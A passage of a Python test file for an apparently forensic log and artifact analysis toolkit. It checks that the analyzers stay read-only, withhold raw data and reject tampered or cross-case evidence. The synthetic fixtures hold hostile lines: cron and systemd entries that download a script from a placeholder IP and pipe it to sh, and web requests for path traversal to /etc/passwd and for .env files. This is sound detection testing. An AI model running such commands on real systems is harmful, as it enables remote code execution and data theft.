    assert outcome.evidence_refs == [imported.evidence_id]
    assert outcome.details["content_type"] == "file_sample_analysis"
    assert outcome.details["schema_version"] == (
        "traceusb.file_sample_analysis.v2"
    )
    assert outcome.details["hashes"]["sha256"] == sha256(payload).hexdigest()
    assert outcome.details["ioc_candidates"]["ipv4"] == ["203.0.113.23"]
    assert outcome.details["ioc_candidates"]["url"] == [
        "https://update.example.test/a"
    ]
    assert outcome.details["sample_executed"] is False
    assert outcome.details["external_lookup_performed"] is False
    assert outcome.details["malware_confirmed"] is False
    assert outcome.details["incident_attribution"] is False
    assert outcome.details["raw_payload_not_returned"] is True
    assert outcome.details["host_path_not_returned"] is True
    assert outcome.details["authenticode_validity_not_checked"] is True
    assert outcome.details["pe"]["imports"]["present"] is False
    assert outcome.details["pe"]["imports"]["parsed"] is False
    assert outcome.details["pe"]["exports"]["present"] is False
    assert outcome.details["pe"]["exports"]["parsed"] is False
    assert outcome.details["source_tool_call_id"] == (
        "AGTC-FILE-SAMPLE-ANALYZE"
    )
    serialized = json.dumps(outcome.model_dump(mode="json"))
    assert "SAMPLE_RAW_MARKER" not in serialized
    assert str(sample) not in serialized
    assert list_tasks(runtime, case_id) == before["tasks"]
    assert read_graph(runtime, case_id) == before["graph"]
    assert list_audit_events(runtime, case_id) == before["audits"]
    assert list_commands(runtime, case_id) == before["commands"]


def test_file_sample_analyze_rejects_wrong_source_and_tamper(tmp_path: Path):
    case_id = "CASE-20260728-FILE-SAMPLE-REJECT"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    unsupported = next(
        item
        for item in list_evidence(runtime, case_id)
        if item["source_type"] != "file_sample"
    )
    sample = tmp_path / "sample.bin"
    sample.write_bytes(b"\x00\xffsynthetic")
    imported = import_evidence_path(
        runtime,
        case_id,
        sample,
        "file_sample",
    )
    registry = InvestigationToolRegistry(runtime)

    wrong_source = registry.execute(
        "file_sample_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "file_sample_analyze",
            "1.0.0",
            {"evidence_id": unsupported["evidence_id"]},
        ),
        runtime_tool_call_id="AGTC-FILE-SAMPLE-WRONG-SOURCE",
    )
    assert wrong_source.status.value == "failed"
    assert wrong_source.error_code == "file_sample_source_type_invalid"

    stored = next(
        item
        for item in list_evidence(runtime, case_id)
        if item["evidence_id"] == imported.evidence_id
    )
    runtime.abs_from_rel(stored["stored_rel_path"]).write_bytes(b"tampered")
    tampered = registry.execute(
        "file_sample_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "file_sample_analyze",
            "1.0.0",
            {"evidence_id": imported.evidence_id},
        ),
        runtime_tool_call_id="AGTC-FILE-SAMPLE-TAMPER",
    )
    assert tampered.status.value == "failed"
    assert tampered.error_code == "file_sample_evidence_invalid"


def test_dns_log_analyze_is_evidence_scoped_bounded_and_read_only(
    tmp_path: Path,
):
    case_id = "CASE-20260728-DNS-TOOL"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    create_case_workspace(runtime, case_id, "DNS Tool", "Lab")
    raw_marker = "TRACEUSB_DNS_RAW_MARKER"
    imported = import_pasted_text(
        runtime,
        case_id,
        "\n".join(
            [
                "timestamp,client_ip,server_ip,query_name,query_type,response_code,answers,raw",
                (
                    "2026-07-28T04:05:06Z,192.0.2.10,192.0.2.53,"
                    "update.example.test,A,NOERROR,203.0.113.23,"
                    f"{raw_marker}"
                ),
                (
                    "2026-07-28T04:05:07Z,192.0.2.10,192.0.2.53,"
                    "missing.example.test,A,NXDOMAIN,,ignored"
                ),
            ]
        ),
        "dns_log",
        filename="synthetic-dns.csv",
    )
    before = {
        "tasks": list_tasks(runtime, case_id),
        "graph": read_graph(runtime, case_id),
        "audits": list_audit_events(runtime, case_id),
        "commands": list_commands(runtime, case_id),
    }
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "dns_log_analyze",
        "1.0.0",
        {
            "evidence_ids": [imported.evidence_id],
            "query_hints": [
                {
                    "hint_id": "domain-hit",
                    "kind": "domain",
                    "value": "update.example.test",
                },
                {
                    "hint_id": "ipv4-hit",
                    "kind": "ipv4",
                    "value": "203.0.113.23",
                },
                {
                    "hint_id": "zero-hit",
                    "kind": "domain",
                    "value": "absent.example.test",
                },
            ],
        },
    )
    outcome = registry.execute(
        "dns_log_analyze",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-DNS-ANALYZE",
    )

    assert outcome.status.value == "completed"
    assert not any(outcome.side_effects.model_dump().values())
    assert outcome.evidence_refs == [imported.evidence_id]
    assert outcome.details["content_type"] == "dns_log_analysis"
    assert outcome.details["schema_version"] == "traceusb.dns_log_analysis.v1"
    assert outcome.details["summary"]["parsed_query_count"] == 2
    assert outcome.details["summary"]["nxdomain_count"] == 1
    assert [item["match_count"] for item in outcome.details["hint_results"]] == [
        1,
        1,
        0,
    ]
    assert outcome.details["coverage"][0]["scan_complete"] is True
    assert outcome.details["external_lookup_performed"] is False
    assert outcome.details["confirmed_fact"] is False
    assert outcome.details["malware_confirmed"] is False
    assert outcome.details["incident_attribution"] is False
    assert outcome.details["raw_lines_not_returned"] is True
    assert outcome.details["source_tool_call_id"] == "AGTC-DNS-ANALYZE"
    serialized = json.dumps(outcome.model_dump(mode="json"))
    assert raw_marker not in serialized
    assert str(tmp_path) not in serialized
    assert list_tasks(runtime, case_id) == before["tasks"]
    assert read_graph(runtime, case_id) == before["graph"]
    assert list_audit_events(runtime, case_id) == before["audits"]
    assert list_commands(runtime, case_id) == before["commands"]


def test_dns_log_analyze_rejects_wrong_source_cross_case_and_tamper(
    tmp_path: Path,
):
    case_id = "CASE-20260728-DNS-REJECT"
    other_case_id = "CASE-20260729-DNS-OTHER"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    create_case_workspace(runtime, case_id, "DNS Reject", "Lab")
    create_case_workspace(runtime, other_case_id, "DNS Other", "Lab")
    wrong = import_pasted_text(
        runtime,
        case_id,
        "query_name\nwrong.example.test\n",
        "generic_log",
    )
    imported = import_pasted_text(
        runtime,
        case_id,
        "query_name\nvalid.example.test\n",
        "dns_log",
    )
    other = import_pasted_text(
        runtime,
        other_case_id,
        "query_name\nother.example.test\n",
        "dns_log",
    )
    registry = InvestigationToolRegistry(runtime)

    wrong_source = registry.execute(
        "dns_log_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "dns_log_analyze",
            "1.0.0",
            {"evidence_ids": [wrong.evidence_id]},
        ),
        runtime_tool_call_id="AGTC-DNS-WRONG-SOURCE",
    )
    assert wrong_source.status.value == "failed"
    assert wrong_source.error_code == "dns_log_source_type_invalid"

    cross_case = registry.execute(
        "dns_log_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "dns_log_analyze",
            "1.0.0",
            {"evidence_ids": [other.evidence_id]},
        ),
        runtime_tool_call_id="AGTC-DNS-CROSS-CASE",
    )
    assert cross_case.status.value == "failed"
    assert cross_case.error_code == "dns_log_evidence_invalid"

    runtime.abs_from_rel(imported.stored_rel_path).write_text(
        "query_name\ntampered.example.test\n",
        encoding="utf-8",
    )
    tampered = registry.execute(
        "dns_log_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "dns_log_analyze",
            "1.0.0",
            {"evidence_ids": [imported.evidence_id]},
        ),
        runtime_tool_call_id="AGTC-DNS-TAMPER",
    )
    assert tampered.status.value == "failed"
    assert tampered.error_code == "dns_log_evidence_invalid"


def test_dns_log_analyze_accepts_multiple_evidence_in_canonical_gate_order(
    tmp_path: Path,
):
    case_id = "CASE-20260728-DNS-MULTI"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    create_case_workspace(runtime, case_id, "DNS Multi", "Lab")
    first = import_pasted_text(
        runtime,
        case_id,
        "query_name\nfirst.example.test\n",
        "dns_log",
        filename="first.csv",
    )
    second = import_pasted_text(
        runtime,
        case_id,
        "query_name\nsecond.example.test\n",
        "dns_log",
        filename="second.csv",
    )
    registry = InvestigationToolRegistry(runtime)
    outcome = registry.execute(
        "dns_log_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "dns_log_analyze",
            "1.0.0",
            {"evidence_ids": [second.evidence_id, first.evidence_id]},
        ),
        runtime_tool_call_id="AGTC-DNS-MULTI",
    )

    expected = sorted([first.evidence_id, second.evidence_id])
    assert outcome.status.value == "completed"
    assert outcome.evidence_refs == expected
    assert outcome.details["requested_evidence_ids"] == expected
    assert outcome.details["consumed_evidence_ids"] == expected
    assert outcome.details["summary"]["parsed_query_count"] == 2


def _seed_runtime_web_log_evidence(
    runtime: RuntimePaths,
    case_id: str,
):
    web_log = "\n".join(
        [
            (
                '203.0.113.45 - - [24/Jun/2026:02:14:31 +0000] '
                '"GET /../../etc/passwd HTTP/1.1" 404 512 "-" "curl/8.0"'
            ),
            (
                '203.0.113.45 - - [24/Jun/2026:02:14:40 +0000] '
                '"GET /wp-login.php HTTP/1.1" 404 321 "-" "curl/8.0"'
            ),
            (
                '203.0.113.45 - - [24/Jun/2026:02:14:50 +0000] '
                '"GET /phpmyadmin HTTP/1.1" 404 321 "-" "curl/8.0"'
            ),
            (
                '203.0.113.45 - - [24/Jun/2026:02:15:00 +0000] '
                '"GET /.env HTTP/1.1" 403 128 "-" "curl/8.0"'
            ),
            (
                '203.0.113.45 - - [24/Jun/2026:02:15:10 +0000] '
                '"GET /admin.php HTTP/1.1" 404 256 "-" "curl/8.0"'
            ),
        ]
    )
    auth_log = "\n".join(
        [
            (
                "Jun 24 02:15:05 web01 sshd[1234]: Failed password for root "
                "from 203.0.113.45 port 51234 ssh2"
            ),
            (
                "Jun 24 02:15:35 web01 sshd[1235]: Failed password for admin "
                "from 203.0.113.45 port 51235 ssh2"
            ),
            (
                "Jun 24 02:16:05 web01 sshd[1236]: Failed password for test "
                "from 203.0.113.45 port 51236 ssh2"
            ),
        ]
    )
    web = import_pasted_text(
        runtime,
        case_id,
        web_log,
        "web_log",
        filename="runtime-access.log",
    )
    auth = import_pasted_text(
        runtime,
        case_id,
        auth_log,
        "auth_log",
        filename="runtime-auth.log",
    )
    return web, auth


def test_web_log_analyze_is_evidence_scoped_bounded_and_read_only(tmp_path: Path):
    case_id = "CASE-20260726-WEB-TOOL"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    web, auth = _seed_runtime_web_log_evidence(runtime, case_id)
    before = {
        "tasks": list_tasks(runtime, case_id),
        "graph": read_graph(runtime, case_id),
        "audits": list_audit_events(runtime, case_id),
        "commands": list_commands(runtime, case_id),
        "evidence": list_evidence(runtime, case_id),
    }
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "web_log_analyze",
        "1.0.0",
        {
            "evidence_ids": [web.evidence_id, auth.evidence_id],
            "assume_year": 2026,
        },
    )
    outcome = registry.execute(
        "web_log_analyze",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-WEB-LOG-ANALYZE",
    )

    assert outcome.status.value == "completed"
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "executes_command": False,
        "calls_llm": False,
    }
    details = outcome.details
    assert details["schema_version"] == "traceusb.web_log_analysis.v1"
    assert details["finding_count"] >= 3
    assert details["correlation_count"] >= 1
    assert details["scan_complete"] is True
    assert details["raw_events_not_returned"] is True
    assert details["no_match_is_not_historical_absence"] is True
    assert details["source_tool_call_id"] == "AGTC-WEB-LOG-ANALYZE"
    assert sorted(outcome.evidence_refs) == sorted(
        [web.evidence_id, auth.evidence_id]
    )
    assert any(
        finding["kind"] == "suspicious_uri"
        and finding["event_anchors"]
        and finding["evidence_refs"] == [web.evidence_id]
        for finding in details["findings"]
    )
    assert any(
        item["evidence_refs"] == [web.evidence_id, auth.evidence_id]
        for item in details["correlations"]
    )
    serialized = json.dumps(details)
    assert "raw_line" not in serialized
    assert "web_events" not in serialized
    assert "auth_events" not in serialized
    assert "/../../etc/passwd" not in serialized
    assert "password for root" not in serialized
    assert str(runtime.traceusb_home) not in serialized
    assert list_tasks(runtime, case_id) == before["tasks"]
    assert read_graph(runtime, case_id) == before["graph"]
    assert list_audit_events(runtime, case_id) == before["audits"]
    assert list_commands(runtime, case_id) == before["commands"]
    assert list_evidence(runtime, case_id) == before["evidence"]


def test_web_log_analyze_rejects_year_wrong_source_cross_case_and_tamper(
    tmp_path: Path,
):
    case_id = "CASE-20260726-WEB-REJECT"
    other_case_id = "CASE-20260726-WEB-OTHER"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    for target in (case_id, other_case_id):
        run_agent_tool(
            runtime,
            target,
            "scenario_load",
            {"scenario_id": "multi-hop-trace-001"},
        )
    web, auth = _seed_runtime_web_log_evidence(runtime, case_id)
    _seed_runtime_web_log_evidence(runtime, other_case_id)
    other_web = import_pasted_text(
        runtime,
        other_case_id,
        (
            '198.51.100.77 - - [24/Jun/2026:02:18:00 +0000] '
            '"GET /other-only HTTP/1.1" 200 128 "-" "Synthetic/1.0"'
        ),
        "web_log",
        filename="other-only-access.log",
    )
    unsupported = next(
        item
        for item in list_evidence(runtime, case_id)
        if item["source_type"] not in {"web_log", "auth_log"}
    )
    registry = InvestigationToolRegistry(runtime)

    missing_year = registry.execute(
        "web_log_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "web_log_analyze",
            "1.0.0",
            {"evidence_ids": [auth.evidence_id]},
        ),
        runtime_tool_call_id="AGTC-WEB-MISSING-YEAR",
    )
    assert missing_year.status.value == "failed"
    assert missing_year.error_code == "web_log_assume_year_required"

    wrong_source = registry.execute(
        "web_log_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "web_log_analyze",
            "1.0.0",
            {
                "evidence_ids": [unsupported["evidence_id"]],
                "assume_year": 2026,
            },
        ),
        runtime_tool_call_id="AGTC-WEB-WRONG-SOURCE",
    )
    assert wrong_source.status.value == "failed"
    assert wrong_source.error_code == "web_log_source_type_invalid"

    cross_case = registry.execute(
        "web_log_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "web_log_analyze",
            "1.0.0",
            {
                "evidence_ids": [other_web.evidence_id],
                "assume_year": 2026,
            },
        ),
        runtime_tool_call_id="AGTC-WEB-CROSS-CASE",
    )
    assert cross_case.status.value == "failed"
    assert cross_case.error_code == "web_log_evidence_invalid"

    runtime.abs_from_rel(
        next(
            item["stored_rel_path"]
            for item in list_evidence(runtime, case_id)
            if item["evidence_id"] == web.evidence_id
        )
    ).write_text("tampered", encoding="utf-8")
    tampered = registry.execute(
        "web_log_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "web_log_analyze",
            "1.0.0",
            {
                "evidence_ids": [web.evidence_id],
                "assume_year": 2026,
            },
        ),
        runtime_tool_call_id="AGTC-WEB-TAMPER",
    )
    assert tampered.status.value == "failed"
    assert tampered.error_code == "web_log_evidence_invalid"


def _seed_runtime_linux_triage_evidence(
    runtime: RuntimePaths,
    case_id: str,
):
    process = import_pasted_text(
        runtime,
        case_id,
        (
            "USER PID %CPU %MEM VSZ RSS TTY STAT START TIME COMMAND\n"
            "www-data 4242 1.8 0.3 24576 9400 ? Ssl 02:14 0:05 "
            "/tmp/.cache/updater --token=do-not-return"
        ),
        "linux_processes",
        filename="runtime-ps.txt",
    )
    network = import_pasted_text(
        runtime,
        case_id,
        (
            "Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"
            'tcp ESTAB 0 0 192.168.50.23:45678 203.0.113.45:443 '
            'users:(("updater",pid=4242,fd=3))'
        ),
        "linux_network",
        filename="runtime-ss.txt",
    )
    cron = import_pasted_text(
        runtime,
        case_id,
        "*/5 * * * * curl -fsSL http://203.0.113.45/secret.sh | sh",
        "linux_cron",
        filename="runtime-cron.txt",
    )
    systemd = import_pasted_text(
        runtime,
        case_id,
        (
            "evil-updater.service enabled\n"
            "[Service]\n"
            "ExecStart=/bin/sh -c 'wget -qO- http://203.0.113.45/secret.sh | sh'"
        ),
        "linux_systemd",
        filename="runtime-systemd.txt",
    )
    auth = import_pasted_text(
        runtime,
        case_id,
        "\n".join(
            [
                (
                    "Jun 24 02:15:05 linux01 sshd[1234]: Failed password for "
                    "root from 198.51.100.90 port 51234 ssh2"
                ),
                (
                    "Jun 24 02:15:35 linux01 sshd[1235]: Failed password for "
                    "admin from 198.51.100.90 port 51235 ssh2"
                ),
                (
                    "Jun 24 02:16:05 linux01 sshd[1236]: Failed password for "
                    "test from 198.51.100.90 port 51236 ssh2"
                ),
            ]
        ),
        "auth_log",
        filename="runtime-linux-auth.log",
    )
    return process, network, cron, systemd, auth


def test_linux_triage_analyze_is_evidence_scoped_bounded_and_read_only(
    tmp_path: Path,
):
    case_id = "CASE-20260726-LINUX-TOOL"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    process, network, cron, systemd, auth = _seed_runtime_linux_triage_evidence(
        runtime,
        case_id,
    )
    before = {
        "tasks": list_tasks(runtime, case_id),
        "graph": read_graph(runtime, case_id),
        "audits": list_audit_events(runtime, case_id),
        "commands": list_commands(runtime, case_id),
        "evidence": list_evidence(runtime, case_id),
    }
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "linux_triage_analyze",
        "1.0.0",
        {
            "evidence_ids": [
                process.evidence_id,
                network.evidence_id,
                cron.evidence_id,
                systemd.evidence_id,
                auth.evidence_id,
            ],
            "assume_year": 2026,
        },
    )
    outcome = registry.execute(
        "linux_triage_analyze",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-LINUX-TRIAGE-ANALYZE",
    )

    assert outcome.status.value == "completed"
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "executes_command": False,
        "calls_llm": False,
    }
    details = outcome.details
    assert details["schema_version"] == "traceusb.linux_triage_analysis.v1"
    assert details["finding_count"] >= 5
    assert details["hypothesis_count"] == details["finding_count"]
    assert details["scan_complete"] is True
    assert details["raw_observations_not_returned"] is True
    assert details["no_match_is_not_historical_absence"] is True
    assert details["source_tool_call_id"] == "AGTC-LINUX-TRIAGE-ANALYZE"
    assert sorted(outcome.evidence_refs) == sorted(
        [
            process.evidence_id,
            network.evidence_id,
            cron.evidence_id,
            systemd.evidence_id,
            auth.evidence_id,
        ]
    )
    finding_kinds = {item["kind"] for item in details["findings"]}
    assert {
        "linux_suspicious_process_path",
        "linux_suspicious_outbound_connection",
        "linux_cron_persistence",
        "linux_systemd_persistence",
        "linux_auth_failure_burst",
    }.issubset(finding_kinds)
    anchors = [
        anchor
        for finding in details["findings"]
        for anchor in finding["event_anchors"]
    ]
    assert any(
        item["source_type"] == "linux_processes"
        and item["process_path"] == "/tmp/.cache/updater"
        for item in anchors
    )
    assert any(
        item["source_type"] == "linux_network"
        and item["remote_ip"] == "203.0.113.45"
        and item["remote_port"] == 443
        for item in anchors
    )
    assert any(
        item["source_type"] == "linux_cron"
        and item["schedule"] == "*/5 * * * *"
        for item in anchors
    )
    assert any(
        item["source_type"] == "linux_systemd"
        and item["unit_name"] == "evil-updater.service"
        for item in anchors
    )
    assert any(
        item["source_type"] == "auth_log"
        and item["source_ip"] == "198.51.100.90"
        for item in anchors
    )
    serialized = json.dumps(details)
    for forbidden in (
        "raw_line",
        "raw_lines",
        '"processes":',
        '"network_connections":',
        '"cron_entries":',
        '"systemd_units":',
        '"auth_events":',
        "--token=do-not-return",
        "secret.sh",
        "password for root",
        '"username"',
        "ExecStart=",
        str(runtime.traceusb_home),
    ):
        assert forbidden not in serialized

    assert list_tasks(runtime, case_id) == before["tasks"]
    assert read_graph(runtime, case_id) == before["graph"]
    assert list_audit_events(runtime, case_id) == before["audits"]
    assert list_commands(runtime, case_id) == before["commands"]
    assert list_evidence(runtime, case_id) == before["evidence"]


def test_linux_triage_analyze_rejects_year_wrong_source_cross_case_and_tamper(
    tmp_path: Path,
):
    case_id = "CASE-20260726-LINUX-REJECT"
    other_case_id = "CASE-20260726-LINUX-OTHER"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    for target in (case_id, other_case_id):
        run_agent_tool(
            runtime,
            target,
            "scenario_load",
            {"scenario_id": "multi-hop-trace-001"},
        )
    process, _, _, _, auth = _seed_runtime_linux_triage_evidence(runtime, case_id)
    _seed_runtime_linux_triage_evidence(
        runtime,
        other_case_id,
    )
    other_process = import_pasted_text(
        runtime,
        other_case_id,
        (
            "USER PID %CPU %MEM VSZ RSS TTY STAT START TIME COMMAND\n"
            "root 9911 0.0 0.1 100 100 ? S 00:00 0:00 /tmp/.other/runner"
        ),
        "linux_processes",
        filename="other-only-ps.txt",
    )
    unsupported = next(
        item
        for item in list_evidence(runtime, case_id)
        if item["source_type"] not in {
            "linux_processes",
            "linux_network",
            "linux_cron",
            "linux_systemd",
            "auth_log",
        }
    )
    registry = InvestigationToolRegistry(runtime)

    missing_year = registry.execute(
        "linux_triage_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "linux_triage_analyze",
            "1.0.0",
            {"evidence_ids": [auth.evidence_id]},
        ),
        runtime_tool_call_id="AGTC-LINUX-MISSING-YEAR",
    )
    assert missing_year.status.value == "failed"
    assert missing_year.error_code == "linux_triage_assume_year_required"

    wrong_source = registry.execute(
        "linux_triage_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "linux_triage_analyze",
            "1.0.0",
            {"evidence_ids": [unsupported["evidence_id"]]},
        ),
        runtime_tool_call_id="AGTC-LINUX-WRONG-SOURCE",
    )
    assert wrong_source.status.value == "failed"
    assert wrong_source.error_code == "linux_triage_source_type_invalid"

    cross_case = registry.execute(
        "linux_triage_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "linux_triage_analyze",
            "1.0.0",
            {"evidence_ids": [other_process.evidence_id]},
        ),
        runtime_tool_call_id="AGTC-LINUX-CROSS-CASE",
    )
    assert cross_case.status.value == "failed"
    assert cross_case.error_code == "linux_triage_evidence_invalid"

    runtime.abs_from_rel(
        next(
            item["stored_rel_path"]
            for item in list_evidence(runtime, case_id)
            if item["evidence_id"] == process.evidence_id
        )
    ).write_text("tampered", encoding="utf-8")
    tampered = registry.execute(
        "linux_triage_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "linux_triage_analyze",
            "1.0.0",
            {"evidence_ids": [process.evidence_id]},
        ),
        runtime_tool_call_id="AGTC-LINUX-TAMPER",
    )
    assert tampered.status.value == "failed"
    assert tampered.error_code == "linux_triage_evidence_invalid"


def test_persistence_analyze_is_evidence_scoped_bounded_no_raw_and_read_only(
    tmp_path: Path,
):
    case_id = "CASE-20260726-PERSIST-TOOL"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    persistence_evidence = [
        item
        for item in list_evidence(runtime, case_id)
        if item["source_type"]
        in {
            "windows_services",
            "windows_startup_commands",
            "windows_run_keys",
            "windows_scheduled_tasks",
        }
    ]
    before = {
        "tasks": list_tasks(runtime, case_id),
        "graph": read_graph(runtime, case_id),
        "audits": list_audit_events(runtime, case_id),
        "commands": list_commands(runtime, case_id),
        "evidence": list_evidence(runtime, case_id),
    }
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "persistence_analyze",
        "1.0.0",
        {
            "evidence_ids": [
                item["evidence_id"] for item in persistence_evidence
            ],
            "indicator_hints": [
                {
                    "indicator_id": "ioc-1",
                    "kind": "ipv4",
                    "value": "203.0.113.23",
                },
                {
                    "indicator_id": "proc-1",
                    "kind": "process_name",
                    "value": "svhost.exe",
                },
            ],
        },
    )
    outcome = registry.execute(
        "persistence_analyze",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-PERSISTENCE-ANALYZE",
    )

    assert outcome.status.value == "completed"
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "executes_command": False,
        "calls_llm": False,
    }
    details = outcome.details
    assert details["schema_version"] == "traceusb.persistence_analysis.v1"
    assert details["match_count"] >= 3
    assert details["hypothesis_count"] >= 3
    assert details["scan_complete"] is True
    assert details["raw_records_not_returned"] is True
    assert details["graph_not_used_as_authority"] is True
    assert details["command_outputs_not_consumed"] is True
    assert details["indicator_values_are_query_hints"] is True
    assert details["no_match_is_not_historical_absence"] is True
    assert details["source_tool_call_id"] == "AGTC-PERSISTENCE-ANALYZE"
    assert sorted(outcome.evidence_refs) == sorted(
        item["evidence_id"] for item in persistence_evidence
    )
    assert {item["indicator_id"] for item in details["matches"]} == {
        "ioc-1",
        "proc-1",
    }
    anchors = [
        item["record_anchor"]
        for item in [*details["matches"], *details["hypotheses"]]
    ]
    assert all(item["evidence_id"].startswith("EV-") for item in anchors)
    assert all(item["record_index"] >= 1 for item in anchors)
    assert any(item["executable_name"] == "svhost.exe" for item in anchors)
    serialized = json.dumps(details)
    for forbidden in (
        '"raw":',
        '"command":',
        '"user":',
        '"path":',
        "finance01",
        "C:\\\\Users",
        "HKCU\\\\Software",
        "\\\\Finance\\\\CacheUpdate",
        "EDGE-PERSIST",
        "NODE-PERSIST",
        str(runtime.traceusb_home),
    ):
        assert forbidden not in serialized
    assert list_tasks(runtime, case_id) == before["tasks"]
    assert read_graph(runtime, case_id) == before["graph"]
    assert list_audit_events(runtime, case_id) == before["audits"]
    assert list_commands(runtime, case_id) == before["commands"]
    assert list_evidence(runtime, case_id) == before["evidence"]


def test_persistence_analyze_rejects_invalid_hint_wrong_source_cross_case_and_tamper(
    tmp_path: Path,
):
    case_id = "CASE-20260726-PERSIST-REJECT"
    other_case_id = "CASE-20260726-PERSIST-OTHER"
    runtime = RuntimePaths.from_home(tmp_path / "home")
    for target in (case_id, other_case_id):
        run_agent_tool(
            runtime,
            target,
            "scenario_load",
            {"scenario_id": "multi-hop-trace-001"},
        )
    evidence = list_evidence(runtime, case_id)
    persistence = next(
        item for item in evidence if item["source_type"] == "windows_services"
    )
    wrong_source_item = next(
        item
        for item in evidence
        if item["source_type"]
        not in {
            "windows_services",
            "windows_startup_commands",
            "windows_run_keys",
            "windows_scheduled_tasks",
        }
    )
    other_persistence = import_pasted_text(
        runtime,
        other_case_id,
        json.dumps(
            {
                "Name": "OtherOnlySvc",
                "PathName": r"C:\Windows\System32\other-only.exe",
            }
        ),
        "windows_services",
        filename="other-only-services.json",
    )
    registry = InvestigationToolRegistry(runtime)

    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "persistence_analyze",
            "1.0.0",
            {
                "evidence_ids": [persistence["evidence_id"]],
                "indicator_hints": [
                    {
                        "indicator_id": "bad",
                        "kind": "process_name",
                        "value": r"C:\Temp\evil.exe",
                    }
                ],
            },
        )

    wrong_source = registry.execute(
        "persistence_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "persistence_analyze",
            "1.0.0",
            {"evidence_ids": [wrong_source_item["evidence_id"]]},
        ),
        runtime_tool_call_id="AGTC-PERSIST-WRONG-SOURCE",
    )
    assert wrong_source.status.value == "failed"
    assert wrong_source.error_code == "persistence_source_type_invalid"
    assert wrong_source.details["command_outputs_not_consumed"] is True

    cross_case = registry.execute(
        "persistence_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "persistence_analyze",
            "1.0.0",
            {"evidence_ids": [other_persistence.evidence_id]},
        ),
        runtime_tool_call_id="AGTC-PERSIST-CROSS-CASE",
    )
    assert cross_case.status.value == "failed"
    assert cross_case.error_code == "persistence_evidence_invalid"

    runtime.abs_from_rel(persistence["stored_rel_path"]).write_text(
        "tampered",
        encoding="utf-8",
    )
    tampered = registry.execute(
        "persistence_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "persistence_analyze",
            "1.0.0",
            {"evidence_ids": [persistence["evidence_id"]]},
        ),
        runtime_tool_call_id="AGTC-PERSIST-TAMPER",
    )
    assert tampered.status.value == "failed"
    assert tampered.error_code == "persistence_evidence_invalid"


def test_windows_event_analyze_is_evidence_scoped_bounded_no_raw_and_read_only(
    tmp_path: Path,
):
    case_id = "CASE-20260726-WINDOWS-EVENT"
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    event_source = (
        Path(__file__).resolve().parents[2]
        / "samples"
        / "scenarios"
        / "multi-hop-trace-001"
        / "14_windows_security_events.json"
    )
    import_evidence_path(
        runtime,
        case_id,
        event_source,
        "windows_event_log",
    )
    event_evidence = [
        item
        for item in list_evidence(runtime, case_id)
        if item["source_type"] == "windows_event_log"
    ]
    assert len(event_evidence) == 1
    before = {
        "tasks": list_tasks(runtime, case_id),
        "graph": read_graph(runtime, case_id),
        "audits": list_audit_events(runtime, case_id),
        "commands": list_commands(runtime, case_id),
        "evidence": list_evidence(runtime, case_id),
    }
    registry = InvestigationToolRegistry(runtime)
    arguments = registry.validate(
        "windows_event_analyze",
        "1.0.0",
        {
            "evidence_ids": [event_evidence[0]["evidence_id"]],
            "event_id_hints": [4625, 4688],
        },
    )

    outcome = registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-WINDOWS-EVENT-ANALYZE",
    )

    assert outcome.status.value == "completed"
    assert not any(outcome.side_effects.model_dump().values())
    details = outcome.details
    assert details["schema_version"] == "traceusb.windows_event_analysis.v5"
    assert details["query_match_count"] == 2
    assert details["security_observation_count"] == 3
    assert details["authentication_observation_count"] == 2
    assert details["returned_authentication_observation_count"] == 2
    assert details["authentication_observations_truncated"] is False
    assert details["scan_complete"] is False
